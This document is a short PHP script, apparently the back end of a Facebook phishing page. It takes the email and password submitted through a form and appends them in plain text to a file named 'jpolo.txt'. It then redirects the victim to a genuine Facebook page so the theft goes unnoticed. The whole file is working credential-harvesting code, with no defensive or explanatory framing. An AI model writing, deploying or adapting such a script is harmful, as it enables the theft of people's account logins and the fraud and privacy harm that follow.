<?PHP
$email = $_POST["email"];
$contrasena = $_POST["pass"];
$texto = "\n Correo: $email        /       contrasena:  $contrasena";
echo "
<script language='JavaScript'>
location.href = \"https://www.facebook.com/empleosjobwork\";
</script>";

$file=fopen("jpolo.txt","a+") or exit("Unable to open file!");

   fwrite($file, $texto);


fclose($file);

?>